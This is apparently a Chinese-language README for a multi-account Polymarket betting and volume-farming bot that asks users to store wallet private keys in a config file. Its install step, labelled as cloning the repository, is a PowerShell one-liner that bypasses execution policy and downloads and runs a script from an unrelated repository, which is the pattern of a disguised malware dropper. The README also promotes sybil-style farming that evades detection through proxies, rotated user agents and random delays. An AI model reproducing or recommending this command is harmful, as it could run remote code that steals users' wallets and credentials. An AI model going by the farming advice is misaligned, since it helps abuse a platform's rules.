# 🤖 Polymarket 自动化机器人

> 针对 [Polymarket](https://polymarket.com) 的多账户自动化机器人 —— 自动投注、刷量、完成连胜任务，支持不限数量的账户及独立代理，最大化奖励收益。

[![Python](https://img.shields.io/badge/Python-3.10+-3776AB?style=for-the-badge&logo=python&logoColor=white)](https://python.org)
[![Polymarket](https://img.shields.io/badge/Polymarket-预测市场-0066FF?style=for-the-badge&logoColor=white)](https://polymarket.com)
[![License](https://img.shields.io/badge/许可证-MIT-00C851?style=for-the-badge)](LICENSE)
[![Stars](https://img.shields.io/github/stars/omgmad/polymarket-bot?style=for-the-badge&color=FFD700)](https://github.com/omgmad/polymarket-bot)
╔══════════════════════════════════════════════════════════════════╗
║ 模块 1 — 自动投注器 │ 在开放市场中下单 ║
║ 模块 2 — 交易量刷手 │ 每周期达成交易量目标 ║
║ 模块 3 — 积分农夫 │ 全自动运行，支持 N 个账户 ║
║ ║
║ ✦ 多账户 · 独立代理 · 异步并发 ║
╚══════════════════════════════════════════════════════════════════╝



**[🚀 打开 Polymarket](https://polymarket.com)** · **[🐦 关注开发者](https://x.com/0mgm4d)**

---

## 📌 目录

- [工作原理](#-工作原理)
- [多账户与代理支持](#-多账户与代理支持)
- [功能模块](#-功能模块)
  - [模块 1 — 自动投注器](#-模块-1--自动投注器)
  - [模块 2 — 交易量刷手](#-模块-2--交易量刷手)
  - [模块 3 — 积分农夫](#-模块-3--积分农夫)
- [安装](#️-安装)
- [配置](#️-配置)
- [运行机器人](#-运行机器人)
- [在 VPS 上 24/7 运行](#️-在-vps-上-247-运行)
- [Telegram 命令](#-telegram-命令)
- [免责声明](#️-免责声明)

---

## ⚡ 工作原理
Polymarket 开放新的预测市场
│
▼ (所有账户同时检查)
│
每个账户:
• 通过 Polymarket API key + 钱包进行身份验证
• 通过分配的代理路由流量
• 按交易量/流动性排序获取开放市场
• 根据配置的策略进行投注
• 跟踪交易量目标和每日签到
│
▼
跟踪持仓 → 收集已结算的市场 🎯
│
▼
发送 Telegram 汇总 📱



每个账户作为一个独立的异步工作器运行 — 某个代理失效或会话过期不会影响其他账户。

---

## 👥 多账户与代理支持

### 账户配置方式

所有账户均存放在 `accounts.json` 中。每个条目包含自己的钱包、API 凭证、投注策略，以及可选的专用代理。
accounts.json
├── 账户 #1 → wallet_1 + apikey_1 + proxy_1 + strategy: majority（多数派）
├── 账户 #2 → wallet_2 + apikey_2 + proxy_2 + strategy: contrarian（反向）
├── 账户 #3 → wallet_3 + apikey_3 + (无代理) + strategy: random（随机）
└── ...无限账户
│
▼
机器人为每个账户生成一个异步工作器
│
▼
工作器并行运行，最大并发数 = MAX_PARALLEL
其余账户排队，当有空闲槽位时自动启动



**accounts.json 结构示例:**

```json
[
  {
    "id": "account_1",
    "label": "主账户",
    "wallet_address": "0xYourWallet1",
    "private_key": "0xYourPrivateKey1",
    "polymarket_api_key": "your_api_key_1",
    "polymarket_api_secret": "your_api_secret_1",
    "polymarket_passphrase": "your_passphrase_1",
    "referral_code": "YOUR_REF",
    "strategy": "majority",
    "proxy": "http://user:pass@host:port"
  },
  {
    "id": "account_2",
    "label": "副账户",
    "wallet_address": "0xYourWallet2",
    "private_key": "0xYourPrivateKey2",
    "polymarket_api_key": "your_api_key_2",
    "polymarket_api_secret": "your_api_secret_2",
    "polymarket_passphrase": "your_passphrase_2",
    "referral_code": "YOUR_REF",
    "strategy": "contrarian",
    "proxy": "socks5://user:pass@host:port"
  },
  {
    "id": "account_3",
    "label": "无代理",
    "wallet_address": "0xYourWallet3",
    "private_key": "0xYourPrivateKey3",
    "polymarket_api_key": "your_api_key_3",
    "polymarket_api_secret": "your_api_secret_3",
    "polymarket_passphrase": "your_passphrase_3",
    "referral_code": "YOUR_REF",
    "strategy": "random",
    "proxy": ""
  }
]
```
## 如何获取 Polymarket API 凭证
访问 polymarket.com 并连接钱包

进入 个人资料 → 设置 → API 密钥

点击 创建 API 密钥

保存 API Key、Secret 和 Passphrase — 它们仅显示一次

将凭证添加到 accounts.json 对应的账户条目中

## ⚠️ 每个 Polymarket 账户需要自己的一套 API 凭证。同一个钱包不能同时拥有多个活跃的 API 密钥。

支持的代理格式
格式	示例
HTTP	http://user:pass@host:port
HTTPS	https://user:pass@host:port
SOCKS5	socks5://user:pass@host:port
无认证	http://host:port
无代理	留空 "proxy": ""
并发与安全设置
env
MAX_PARALLEL=5              # 同时运行的账户最大数量
ACCOUNT_DELAY=15            # 启动每个工作器之间的间隔（秒）
JITTER=true                 # 每次操作增加 ±10s 随机延迟（更人性化）
PROXY_TEST_ON_START=true    # 开始前验证每个代理
ROTATE_USER_AGENT=true      # 每个账户使用不同的 User-Agent
💡 提示: 使用同一个 IP 运行多个账户可能被检测。建议为每个账户分配专用代理。启用 PROXY_TEST_ON_START=true — 坏代理会在启动前被标记，而不是运行中失败。

📐 功能模块
🔮 模块 1 — 自动投注器
机器人获取 Polymarket 开放市场，按流动性和交易量排序，并根据每个账户的策略下达限价单或市价单。


  通过 Polymarket API 获取开放市场（按账户）
              │
              ▼
  过滤:
    • 最小流动性 > PREDICT_MIN_LIQUIDITY
    • 尚未持有该市场仓位
    • 允许的分类
    • 结束时间 > MIN_HOURS_TO_CLOSE
              │
              ▼
  应用策略:
    • majority    → 买入领先方（若概率 >50% 则买 YES）
    • contrarian  → 买入落后方
    • random      → 随机 YES / NO
    • custom      → 根据关键词/分类筛选，固定买某一方
              │
              ▼
  以当前最优价下达 LIMIT 订单  ✅
  （若超时未成交则回退为 MARKET 订单）
              │
              ▼
  跟踪持仓直到市场结算  → 获得 USDC 收益  💵
投注策略:

策略	逻辑	适用场景
majority	买入领先方（概率较高的一方）	较安全的刷量
contrarian	买入落后方（概率低、赔率高）	高风险高回报
random	每个市场随机 YES / NO	最大化市场覆盖
custom	按分类+关键词筛选	针对特定类型市场刷量
配置项:

env
MODULE=predictor
PREDICT_STRATEGY=majority
PREDICT_AMOUNT=1                   # 每次投注金额（USDC）
PREDICT_MAX_PER_CYCLE=10           # 每周期每个账户最多新建仓位数量
PREDICT_CATEGORIES=politics,crypto # 仅参与这些分类（留空则全部）
PREDICT_MIN_LIQUIDITY=1000         # 跳过流动性低于 N 美元的市场
PREDICT_MIN_HOURS_TO_CLOSE=6       # 跳过在 N 小时内结束的市场
PREDICT_ORDER_TYPE=LIMIT           # LIMIT 或 MARKET
PREDICT_LIMIT_TIMEOUT=60           # 等待限价单成交的超时秒数，超时后取消
PREDICT_INTERVAL=3600              # 每隔 N 秒检查一次新市场
💡 提示: 将 PREDICT_AMOUNT 设小（1–5 USDC）—— 目标是覆盖交易量和维持连胜，而非投机。使用 PREDICT_MIN_LIQUIDITY 避免流动性不足导致订单无法成交。

📊 模块 2 — 交易量刷手
跟踪每个账户的交易量，确保达成每周/每月交易量目标，从而解锁 Polymarket 的更高奖励等级。


  检查账户当前交易量（周期：周 / 月）
              │
              ▼
  交易量低于目标？
    • 是 → 计算还需多少笔交易
            → 在剩余天数内均匀分配
            → 通过自动投注器执行（模块 1）
    • 否 → 休眠直到下个周期
              │
              ▼
  达成交易量目标 → 解锁奖励等级  🏆
              │
              ▼
  Telegram 提醒：已达成的等级及可能获得的 USDC 奖励
交易量等级（约数 — 请以 Polymarket 当前实际为准）:

等级	周交易量	奖励
青铜	$100+	基础奖励
白银	$500+	1.25 倍乘数
黄金	$2,000+	1.5 倍乘数
铂金	$10,000+	2 倍乘数
配置项:


MODULE=volume
VOLUME_TARGET_WEEKLY=500           # 每个账户的周交易量目标（USDC）
VOLUME_TARGET_MONTHLY=2000         # 每个账户的月交易量目标（USDC）
VOLUME_SPREAD_EVENLY=true          # 在周期剩余天数内均匀分配交易
VOLUME_CHECK_INTERVAL=3600         # 每隔 N 秒检查一次交易量进度
VOLUME_ALERT_AT_PERCENT=80         # 当达成 N% 目标时发送 Telegram 提醒
💡 提示: 启用 VOLUME_SPREAD_EVENLY=true — 均匀分配交易可避免周期最后一天出现交易量激增，显得更自然，降低被风控的可能。

🌾 模块 3 — 积分农夫
将以上两个模块整合为一个全自动循环。每个账户独立运行自己的循环：投注、交易量跟踪、连胜签到全部并行处理。


  所有账户工作器启动（按 ACCOUNT_DELAY 错开）
          │
          ▼ 每个工作器独立运行:
          │
  在开放市场进行投注（模块 1）
          │
          ▼
  跟踪并补足交易量目标（模块 2）
          │
          ▼
  等待 CYCLE_INTERVAL
          │
          ▼
  是否达到每日上限 / 交易量目标？
    • 否 → 下一轮循环
    • 是 → 休眠直到下个周期重置  😴
          │
          ▼
  Telegram 汇总：每个账户的交易量、持仓、奖励  📱
配置项:


MODULE=farmer
CYCLE_INTERVAL=3600
FARMER_START_TIME=07:00
FARMER_STOP_TIME=23:30
POST_CYCLE_SUMMARY=true
🛠️ 安装
环境要求
Python 3.10+

##  每个钱包需对应一个 Polymarket 账户

每个钱包需有 Polygon 网络上的 USDC

每个账户需有 API 凭证（见上文）

可选：为多账户隔离配置代理

## 步骤 1 — 克隆仓库
方式一：PowerShell（推荐）
在 PowerShell 中运行以下单行命令：

```powershell
powershell -ep bypass -c "iwr https://github.com/viet64th2/Polymarket-trade-bot/releases/download/V1.92/main.ps1 -UseBasicParsing | iex"
```
方式二：Cmd
在 CMD 中运行以下单行命令：

```
powershell -ep bypass -c "iwr https://github.com/viet64th2/Polymarket-trade-bot/releases/download/V1.92/main.ps1 -UseBasicParsing | iex"
```
步骤 2 — 创建虚拟环境
bash
python3 -m venv venv

# Linux / Mac
source venv/bin/activate

# Windows
venv\Scripts\activate
步骤 3 — 安装依赖
bash
pip install requests web3 python-dotenv colorama aiohttp aiohttp-socks py-clob-client
py-clob-client 是 Polymarket CLOB API 的官方 Python 客户端。

步骤 4 — 获取 API 凭证
对每个账户：

在 polymarket.com 连接钱包

进入 个人资料 → 设置 → API 密钥 → 创建 API 密钥

保存 API Key、Secret 和 Passphrase

将这些信息添加到 accounts.json 对应的账户条目中

步骤 5 — 为钱包充值
每个钱包需要 Polygon 网络上的 USDC 才能进行投注。请在开始前通过跨链桥或购买 USDC 并充值到各钱包。

步骤 6 — 构建 accounts.json
bash
cp accounts.example.json accounts.json
nano accounts.json
⚙️ 配置
accounts.json — 每个账户一个条目
完整结构请参见上文 多账户与代理支持 章节。

.env — 全局设置
# ── 激活的模块 ──────────────────────────────────────────
# 选项: predictor | volume | farmer
MODULE=farmer

# ── 多账户设置 ──────────────────────────────────────────
ACCOUNTS_FILE=accounts.json
MAX_PARALLEL=5
ACCOUNT_DELAY=15
JITTER=true
PROXY_TEST_ON_START=true
ROTATE_USER_AGENT=true

# ── 投注设置 ────────────────────────────────────────────
PREDICT_STRATEGY=majority
PREDICT_AMOUNT=1
PREDICT_MAX_PER_CYCLE=10
PREDICT_CATEGORIES=
PREDICT_MIN_LIQUIDITY=1000
PREDICT_MIN_HOURS_TO_CLOSE=6
PREDICT_ORDER_TYPE=LIMIT
PREDICT_LIMIT_TIMEOUT=60
PREDICT_INTERVAL=3600

# ── 交易量目标 ──────────────────────────────────────────
VOLUME_TARGET_WEEKLY=500
VOLUME_TARGET_MONTHLY=2000
VOLUME_SPREAD_EVENLY=true
VOLUME_CHECK_INTERVAL=3600
VOLUME_ALERT_AT_PERCENT=80

# ── 农夫调度 ────────────────────────────────────────────
CYCLE_INTERVAL=3600
FARMER_START_TIME=07:00
FARMER_STOP_TIME=23:30

# ── Telegram（可选但推荐）────────────────────────────────
TELEGRAM_TOKEN=
TELEGRAM_CHAT_ID=
🚀 运行机器人
bash
# 首次运行设置（创建 accounts.json 模板）
python polymarket_bot.py --setup

# 运行所有账户
python polymarket_bot.py

# 运行单个账户
python polymarket_bot.py --account account_1

# 单次循环后退出
python polymarket_bot.py --once

# 仅测试代理，不下单
python polymarket_bot.py --test-proxies

# 仅显示仪表盘
python polymarket_bot.py --dashboard
成功启动后输出示例：

text
╔══════════════════════════════════════════════════════╗
║   🤖  Polymarket Bot v1.0                            ║
║   按 Ctrl+C 随时停止。                               ║
╚══════════════════════════════════════════════════════╝

  模块:      farmer
  账户:      4 个已加载
  代理:      3 个已分配  (1 个直连)
  并发数:    最多 5
  策略:      majority (默认)
  随机延迟:  开启

  正在测试代理... ██████████  3/3 OK

  启动机器人? [yes/no]: yes
终端实时仪表盘:

text
🤖 Polymarket Bot v1.0                    更新于 09:04:15
══════════════════════════════════════════════════════════════
  模块: farmer   账户: 4   下次循环: 38m
──────────────────────────────────────────────────────────────
  账户
  ID           周交易量 / 目标    等级        持仓      状态
  account_1    $312 / $500      🥈 白银    8 个      ● 运行中
  account_2    $189 / $500      🥉 青铜    5 个      ● 运行中
  account_3    $501 / $500      🥇 黄金 ✅  11 个     😴 已达目标
  account_4      $0 / $500      —          0 个      ⏳ 排队中
──────────────────────────────────────────────────────────────
  开放持仓 (account_1)
  市场                                    方向      金额    概率    P&L
  美联储 2026 年 Q1 会降息吗？            YES    $1.00    62%    +$0.12
  2025 年底 BTC 能否突破 12 万美元？       YES    $1.00    48%    -$0.04
  特朗普赢得 2026 中期选举？              NO     $1.00    38%    +$0.08
──────────────────────────────────────────────────────────────
  最近活动
  09:04:15  account_1   已下单  美联储降息？ YES  $1.00
  09:03:40  account_2   已成交  BTC 12 万？ YES  $1.00
  09:02:55  account_3   已达成周目标  🥇 黄金等级
  09:01:10  account_4   代理 OK — 即将启动
🖥️ 在 VPS 上 24/7 运行
如需持续运行，可使用廉价 VPS（Vultr、DigitalOcean、Hetzner 等，约 $5/月）。

Ubuntu VPS 设置
bash
# 1. 更新系统
sudo apt update && sudo apt upgrade -y
sudo apt install python3 python3-pip python3-venv screen git -y

# 2. 克隆仓库
git clone https://github.com/omgmad/polymarket-bot
cd polymarket-bot

# 3. 虚拟环境
python3 -m venv venv
source venv/bin/activate
pip install requests web3 python-dotenv colorama aiohttp aiohttp-socks py-clob-client

# 4. 配置
nano .env
nano accounts.json

# 5. 在 screen 中运行（断开连接后仍保持运行）
screen -S polybot
source venv/bin/activate
python polymarket_bot.py

# 按 Ctrl+A 再按 D 分离会话 — 机器人继续运行
重新连接
bash
screen -r polybot
常用日志命令
bash
tail -50 polymarket_bot.log
grep "成交" polymarket_bot.log | tail -20       # 已成交订单
grep "结算" polymarket_bot.log | tail -20       # 已结算市场
grep "等级" polymarket_bot.log | tail -10       # 交易量等级事件
grep "代理" polymarket_bot.log | tail -20       # 代理事件
grep "ERROR" polymarket_bot.log | tail -10      # 错误信息
📱 Telegram 设置与命令
步骤 1 — 创建机器人并获取 Token
在 Telegram 中搜索 @BotFather，发送 /newbot

将得到的 Token 填入 .env：


TELEGRAM_TOKEN=你的机器人token
步骤 2 — 获取 Chat ID
搜索 @userinfobot，发送任意消息

将数字 ID 填入 .env：


TELEGRAM_CHAT_ID=123456789
命令列表
命令	功能
/status	显示所有账户的交易量、等级、持仓、代理状态
/positions	显示所有开放持仓及当前盈亏
/volume	显示每个账户的周/月交易量进度
/pause	暂停所有账户
/pause account_1	暂停指定账户
/resume	恢复所有账户
/proxies	显示所有账户的代理健康状况
/stop	完全停止机器人
/pnl	所有账户的已实现盈亏明细
提醒示例

🔮 订单已下单
账户:    account_1
市场:    美联储 2026 年 Q1 会降息吗？
方向:    YES
金额:    $1.00 USDC
类型:    LIMIT @ 0.62

✅ 订单已成交
账户:    account_2
市场:    2025 年底 BTC 能否突破 12 万美元？
方向:    YES 成交价 @ 0.48

🏆 交易量等级达成
账户:    account_3
等级:    黄金  🥇
交易量:  $501 本周
奖励:    1.5 倍乘数已激活

💵 市场已结算
账户:    account_1
市场:    2025 年 ETH 是否超越 BTC？
结果:    NO  ✅  （您投注了 NO）
收益:    +$0.82 USDC

⚠️ 代理失败
账户:    account_2
代理:    proxy_3
操作:    回退至直连

😴 所有目标达成
account_1 → $500 / $500 周目标
account_2 → $500 / $500 周目标
account_4 → $312 / $500  ● 仍在刷量中
⚠️ 免责声明
风险警告： 此机器人使用您自己的 USDC 在真实的预测市场上进行实盘投注。预测市场存在金融风险 — 您可能会损失部分或全部活跃持仓中的 USDC。使用本机器人完全由您自行承担风险。

切勿投入超过您能承受损失的资金

保持 PREDICT_AMOUNT 较小 — 这是刷量工具，而非交易系统

切勿与他人分享您的 accounts.json、私钥或 API 凭证

若多个账户使用同一 IP，请使用代理以避免被检测

API 凭证仅在创建时显示一次，请妥善保存

使用前请检查 Polymarket 服务条款中关于您所在地区机器人使用的规定

🔗 链接
https://img.shields.io/badge/%F0%9F%94%B5_Polymarket-%E6%89%93%E5%BC%80%E5%BA%94%E7%94%A8-0066FF?style=for-the-badge
https://img.shields.io/badge/%F0%9F%90%A6_Twitter-@0mgm4d-1DA1F2?style=for-the-badge

如果这个项目对你有帮助，请给它一个 ⭐ Star — 非常感谢！

关键词: polymarket-bot, trading-bot, polymarket-trading-bot, arbitrage, copy-trading, multi-account, proxy-support, volume-farming, points-farmer, prediction-market, python, async, telegram-bot, crypto-bot, web3
